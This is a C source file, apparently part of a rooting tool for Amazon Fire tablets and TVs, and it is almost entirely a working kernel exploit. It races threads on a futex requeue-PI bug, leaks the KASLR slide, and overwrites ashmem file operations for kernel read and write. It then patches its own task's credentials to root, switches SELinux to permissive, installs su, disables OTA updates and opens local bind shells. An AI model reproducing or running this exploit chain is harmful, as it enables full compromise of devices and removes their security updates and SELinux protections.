        execv(argv[0], (char *const *)argv);
        _exit(127);
    }
    int status = 0;
    while (waitpid(child, &status, 0) < 0 && errno == EINTR) {
    }
    return WIFEXITED(status) && WEXITSTATUS(status) == 0;
}

static void disable_ota(const struct gl_runtime *runtime) {
    if (strcmp(runtime->manufacturer, "Amazon") != 0)
        return;
    int fire_tv = strncmp(runtime->model, "AFT", 3) == 0;
    const struct ota_cmd *list = fire_tv ? OTA_FIRETV : OTA_TABLET;
    unsigned count = fire_tv ? (unsigned)(sizeof(OTA_FIRETV) / sizeof(OTA_FIRETV[0]))
                             : (unsigned)(sizeof(OTA_TABLET) / sizeof(OTA_TABLET[0]));
    info("disabling ota with the %s package set", fire_tv ? "fire tv" : "tablet");
    unsigned applied = 0;
    for (unsigned i = 0; i < count; i++) {
        const char *argv[] = {"/system/bin/pm", list[i].action, list[i].pkg, NULL};
        if (run_as_root(argv))
            applied++;
        else
            info("pm %s %s did not apply", list[i].action, list[i].pkg);
    }
    const char *sync_argv[] = {"/system/bin/sync", NULL};
    run_as_root(sync_argv);
    if (applied == count)
        good("ota disabled, %u of %u commands applied", applied, count);
    else
        bad("ota partly disabled, %u of %u commands applied", applied, count);
}

static uint64_t leak_bootid_slide(void) {
    if (!g_profile.addr.leak_sink || !g_profile.addr.leak_value || !g_profile.addr.leak_text_anchor ||
        !g_profile.addr.page_offset || g_profile.addr.phys_load < g_profile.addr.phys_offset) {
        info("profile has no boot_id leak gadget, trying perf sampling");
        return gl_leak_kaslr_slide(g_profile.addr.kernel_image_base);
    }
    uint64_t value_alias = gl_dmap_alias(g_profile.addr.page_offset, g_profile.addr.kernel_image_base,
                                         g_profile.addr.phys_offset, g_profile.addr.phys_load,
                                         g_profile.addr.leak_value);
    uint64_t sink_alias = gl_dmap_alias(g_profile.addr.page_offset, g_profile.addr.kernel_image_base,
                                        g_profile.addr.phys_offset, g_profile.addr.phys_load,
                                        g_profile.addr.leak_sink);
    uint64_t lin_lo = g_profile.addr.page_offset;
    uint64_t lin_hi = g_profile.addr.page_offset + (GL_HEAP_HIGH - GL_HEAP_LOW);
    if (value_alias < lin_lo || value_alias >= lin_hi || sink_alias < lin_lo ||
        sink_alias >= lin_hi) {
        bad("boot_id leak aliases 0x%llx 0x%llx fall outside the linear map",
            (unsigned long long)value_alias, (unsigned long long)sink_alias);
        return GL_SLIDE_BAD;
    }
    g_leak_anchor = g_profile.addr.leak_text_anchor;
    info("boot_id leak writes loggers alias 0x%llx into boot_id data 0x%llx",
         (unsigned long long)value_alias, (unsigned long long)sink_alias);

    int pfd[2];
    if (pipe(pfd)) {
        bad("boot_id leak pipe failed, errno %d", errno);
        return GL_SLIDE_BAD;
    }
    pid_t child = fork();
    if (child < 0) {
        bad("boot_id leak fork failed, errno %d", errno);
        close(pfd[0]);
        close(pfd[1]);
        return GL_SLIDE_BAD;
    }
    if (child == 0) {
        close(pfd[0]);
        uint64_t slide = GL_SLIDE_BAD;
        g_leak_mode = 1;
        if (prepare_stack_stamp() && prepare_reclaimed_page()) {
            make_reclaimed_leak_payload(value_alias, sink_alias);
            stamp_fill(STAMP_LEN, STAMP_NICE_A);
            pthread_t w, o, c;
            pthread_create(&w, NULL, waiter_fn, NULL);
            pthread_create(&o, NULL, owner_fn, NULL);
            pthread_create(&c, NULL, consumer_fn, NULL);
            while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
                usleep(1000);
            usleep(200000);
            errno = 0;
            syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
            unsigned waited = 0;
            while (!atomic_load(&consumer_done) && waited < STAMP_WAIT_MS) {
                usleep(1000);
                waited++;
            }
            if (g_leak_slide)
                slide = g_leak_slide;
            else {
                uint64_t late = gl_bootid_read_slide(g_leak_anchor);
                if (late != GL_SLIDE_BAD)
                    slide = late;
            }
        }
        (void)!write(pfd[1], &slide, sizeof(slide));
        _exit(0);
    }
    close(pfd[1]);
    uint64_t slide = GL_SLIDE_BAD;
    ssize_t got = read(pfd[0], &slide, sizeof(slide));
    close(pfd[0]);
    int status = 0;
    while (waitpid(child, &status, 0) < 0 && errno == EINTR) {
    }
    if (got != (ssize_t)sizeof(slide))
        return GL_SLIDE_BAD;
    return slide;
}

static int relocate_profile_for_kaslr(void) {
    if (!g_profile.exploit.kaslr)
        return 1;
    if (!g_profile.addr.kernel_image_base) {
        bad("kaslr profile has no kernel_image_base to anchor the slide");
        return 0;
    }
    uint64_t slide = leak_bootid_slide();
    if (slide == GL_SLIDE_BAD) {
        if (g_profile.addr.leak_sink && g_profile.addr.leak_value && g_profile.addr.leak_text_anchor &&
            g_profile.addr.page_offset)
            bad("boot_id gadget ran but did not leak a valid kernel base");
        else
            bad("could not leak the kernel base, no boot_id gadget and perf sampling is blocked");
        return 0;
    }
    if (slide == 0) {
        info("kaslr slide is zero, kernel loaded at its link address");
        return 1;
    }
    good("kaslr slide 0x%llx", (unsigned long long)slide);
    g_profile.addr.init_task += slide;
    g_profile.addr.pi_task += slide;
    g_profile.addr.ashmem_fops += slide;
    g_profile.addr.ashmem_misc_fops += slide;
    g_profile.addr.ashmem_open += slide;
    g_profile.addr.ashmem_release += slide;
    g_profile.addr.ashmem_ioctl += slide;
    g_profile.addr.ashmem_mmap += slide;
    g_profile.addr.configfs_read_file += slide;
    g_profile.addr.configfs_write_file += slide;
    g_profile.addr.selinux_enforcing += slide;
    g_profile.addr.kernel_image_base += slide;
    if (g_profile.addr.init_cred)
        g_profile.addr.init_cred += slide;
    if (g_profile.addr.bootid_data)
        g_profile.addr.bootid_data += slide;
    if (g_profile.addr.scratch_base)
        g_profile.addr.scratch_base += slide;
    return 1;
}

static int gl_finish_root(const struct gl_runtime *runtime, int no_shell, int want_menu) {
    const char *su = gl_shell_install_su();
    if (su) {
        const char *on_path = gl_shell_bind_su(NULL, 0);
        if (on_path)
            good("su on PATH at %s", on_path);
        else
            good("su ready at %s", su);
    } else {
        bad("su install failed, use --shell for a root shell");
    }
    disable_ota(runtime);
    if (g_is_amazon) {
        const char *menu = gl_shell_write_menu();
        if (menu)
            info("utility menu at %s, open it with --menu", menu);
    }
    if (bind_listener >= 0)
        info("bind shell on 127.0.0.1:%d", GL_BIND_SHELL_PORT);
    if (lm_listener >= 0)
        info("raw shell on 127.0.0.1:%d for launcher manager", GL_LM_SHELL_PORT);

    pid_t daemon = fork();
    if (daemon < 0) {
        bad("cannot fork the root daemon, errno %d", errno);
        return 4;
    }
    if (daemon == 0) {
        setsid();
        int dn = open("/dev/null", O_RDWR);
        if (dn >= 0) {
            dup2(dn, 0);
            dup2(dn, 1);
            dup2(dn, 2);
        }
        root_server();
        _exit(0);
    }
    good("root ready, daemon pid %d", daemon);

    if (no_shell)
        return 0;

    if (want_menu) {
        gl_shell_exec_menu();
        bad("cannot open the menu, the daemon still holds root");
        return 5;
    }

    info("root shell, type exit to leave");

    if (gl_shell_run_here() < 0) {
        bad("cannot start a root shell, the daemon still holds root");
        return 5;
    }
    return 0;
}

#include "gl_ldisc.h"
#include "gl_stamp.h"

int main(int argc, char **argv) {
    if (argc >= 1 && gl_shell_invoked_as_su(argv[0]))
        return root_su(argc, argv);
    if (argc >= 2 && !strcmp(argv[1], "--client"))
        return root_client(argc, argv);
    if (argc == 2 && !strcmp(argv[1], "--shell"))
        return root_su(1, argv);

    setvbuf(stderr, NULL, _IONBF, 0);
    int no_shell = 0;
    int check_only = 0;
    int want_menu = 0;
    if (argc == 2 && !strcmp(argv[1], "--menu")) {
        int opened = root_menu();
        if (opened >= 0)
            return opened;
        want_menu = 1;
    } else {
        for (int i = 1; i < argc; i++) {
            if (!strcmp(argv[i], "--profiles")) {
                gl_profile_list();
                return 0;
            }
            if (!strcmp(argv[i], "--no-shell")) {
                no_shell = 1;
                continue;
            }
            if (!strcmp(argv[i], "--check")) {
                check_only = 1;
                continue;
            }
            usage(argv[0]);
            return 64;
        }
    }

    struct gl_runtime runtime;
    char profile_error[512] = {0};
    if (!gl_runtime_read(&runtime, profile_error, sizeof(profile_error))) {
        bad("cannot identify this device, %s", profile_error);
        return 64;
    }
    g_is_amazon = strcmp(runtime.manufacturer, "Amazon") == 0;
    if (!gl_profile_select(NULL, &runtime, &g_profile, profile_error,
                              sizeof(profile_error)) ||
        !validate_loaded_profile(profile_error, sizeof(profile_error))) {
        bad("no profile for this kernel, %s", profile_error);
        gl_runtime_print(&runtime);
        gl_profile_explain(&runtime);
        return 64;
    }
    gl_profile_print(&g_profile, &runtime);
    if (check_only) {
#if STAMP_SWEEP_METHODS
        report_perf_access();
#endif
        return 0;
    }

    if (g_profile.layout.mm_obj_size)
        g_mm_obj_size = g_profile.layout.mm_obj_size;

    if (!relocate_profile_for_kaslr())
        return 2;

    if (!strcmp(g_profile.exploit.path, "tty-ldisc-callgadget-v1")) {
        g_reclaim_fill = gl_ldisc_fill_page;
        if (!prepare_reclaimed_page()) {
            bad("cannot prepare a writable kernel page");
            return 2;
        }
        return gl_ldisc_root(&runtime, no_shell, want_menu);
    }

    if (!strcmp(g_profile.exploit.path, "futex-stamp-cred-v1"))
        return gl_stamp_root(&runtime, no_shell, want_menu);

    if (!prepare_stack_stamp()) {
#if STAMP_SWEEP_METHODS
        if (!g_stamp_exhausted)
#endif
            bad("cannot open the stamping socket, errno %d", errno);
        return 2;
    }

#if GL_ION_AVAILABLE
    if (!strcmp(g_profile.exploit.path, "ion-phys-v1")) {
        if (!gl_ion_prepare_page()) {
            bad("cannot prepare the ion carrier page");
            return 2;
        }
    } else
#endif
    if (!prepare_reclaimed_page()) {
        bad("cannot prepare a writable kernel page");
        return 2;
    }
    make_reclaimed_write_payload(ASHMEM_MISC_FOPS);
    stamp_fill(STAMP_LEN, STAMP_NICE_A);

    pthread_t w, o, c;
    pthread_create(&w, NULL, waiter_fn, NULL);
    pthread_create(&o, NULL, owner_fn, NULL);
    pthread_create(&c, NULL, consumer_fn, NULL);
    while (!atomic_load(&waiter_waiting) || !atomic_load(&owner_started))
        usleep(1000);
    usleep(200000);
    errno = 0;
    syscall(__NR_futex, &f_wait, FUTEX_CMP_REQUEUE_PI, 1, (void *)1, &f_pi_target, 0);
    if (errno != EDEADLK)
        bad("cmp_requeue_pi returned errno %d, wanted %d", errno, EDEADLK);
    unsigned waited = 0;
    while (!atomic_load(&consumer_done) && waited < STAMP_WAIT_MS) {
        usleep(1000);
        waited++;
    }
    if (!atomic_load(&consumer_done)) {
        bad("pi chain walk is spinning, reboot the device");
        return 6;
    }
    int hit = g_stamp_hit;
    if (hit < 0)
        hit = find_fake_fops_word(STAMP_FOPS_WITNESS, ASHMEM_MISC_FOPS);
    if (hit < 0) {
        bad("write did not land, reboot the device");
        return 6;
    }
    good("fops overwritten, stamp offset %d", g_stamp_offset);
    int afd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
    if (afd < 0) {
        bad("cannot open /dev/ashmem, errno %d", errno);
        return 5;
    }
    gl_word check = 0;
    if (!kernel_read_word(afd, g_fake_fops + FOPS_SLOT(fops_read_off, FOPS_READ), &check) ||
        check != fops_fn(CONFIGFS_READ_FILE)) {
        bad("kernel read came back 0x%llx, errno %d", GL_A(check), errno);
        for (;;)
            sleep(3600);
    }
    good("kernel read and write live");
#if GL_KERNEL64
    repair_fake_fops(afd);
#endif

    if (!validate_runtime_profile(afd)) {
        bad("profile does not match this kernel, holding the reclaim");
        for (;;)
            sleep(3600);
    }

    if (!prepare_root_listener()) {
        bad("no command socket, holding the reclaim");
        for (;;)
            sleep(3600);
    }

    g_krw_fd = afd;
    gl_word current_task = find_current_task(afd);
    if (!current_task) {
        bad("cannot find this task in the task list, holding the reclaim");
        for (;;)
            sleep(3600);
    }
    if (!patch_task_credentials(afd, current_task, (uint32_t)getuid(), (uint32_t)getgid())) {
        bad("credential patch failed for task 0x%llx", GL_A(current_task));
        for (;;)
            sleep(3600);
    }
    set_selinux_permissive(afd);
    if (getuid() != 0 || geteuid() != 0)
        return 3;

    return gl_finish_root(&runtime, no_shell, want_menu);
}
